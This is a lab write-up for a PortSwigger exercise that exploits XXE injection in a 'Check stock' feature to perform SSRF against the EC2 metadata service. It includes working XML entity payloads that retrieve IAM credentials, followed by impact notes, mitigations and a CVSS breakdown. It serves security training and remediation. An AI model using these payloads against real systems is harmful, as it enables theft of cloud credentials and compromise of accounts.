# Title: XML External Entity (XXE) Injection to Perform Server-Side Request Forgery (SSRF)

**Lab URL:** https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-perform-ssrf

## Description

The application is vulnerable to XXE injection in the "Check stock" functionality. The server runs on an EC2 instance with an accessible metadata endpoint at `http://169.254.169.254/`. By defining an external entity pointing to this internal URL, an attacker can perform SSRF to retrieve sensitive cloud instance metadata, including IAM credentials.

## Steps to Exploit

1. Navigate to any product page and click **Check stock**.
2. Intercept the request in Burp Suite.
3. Modify the XML body to include an external entity pointing to the EC2 metadata endpoint.
4. Forward the request and observe the response to discover the directory listing.
5. Iteratively traverse the metadata path to reach the IAM security credentials.

## Proof of Concept

**Step 1 — Discover metadata root:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/"> ]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
```

Response returns: `latest`

**Step 2 — Traverse to IAM credentials:**

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"> ]>
```

Response returns the full IAM `SecretAccessKey`, `AccessKeyId`, and `Token`.

## Impact

- Server-Side Request Forgery allowing access to internal services.
- Exposure of cloud instance IAM credentials (AccessKeyId, SecretAccessKey, Token).
- Potential full compromise of the cloud account.
- Lateral movement within the cloud infrastructure.
- Complete loss of confidentiality of cloud credentials.

## Mitigation / Remediation

1. Disable external entity processing and DTD processing in the XML parser.
2. Enforce IMDSv2 (Instance Metadata Service v2) which requires session tokens.
3. Use network-level controls to restrict access to the metadata endpoint.
4. Apply the principle of least privilege to IAM roles attached to instances.

## CVSS Score

**CVSS v3.1 Score: 9.1 (Critical)**

**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`

### CVSS Justification

| Metric | Value | Rationale |
|---|---|---|
| Attack Vector | Network | Exploitable remotely through the stock check feature |
| Attack Complexity | Low | No special conditions required |
| Privileges Required | None | No authentication needed |
| User Interaction | None | No user action required |
| Scope | Unchanged | Impact on the server and cloud infrastructure |
| Confidentiality Impact | High | Exposure of IAM credentials |
| Integrity Impact | High | Stolen credentials allow modification of cloud resources |
| Availability Impact | None | No direct service disruption |
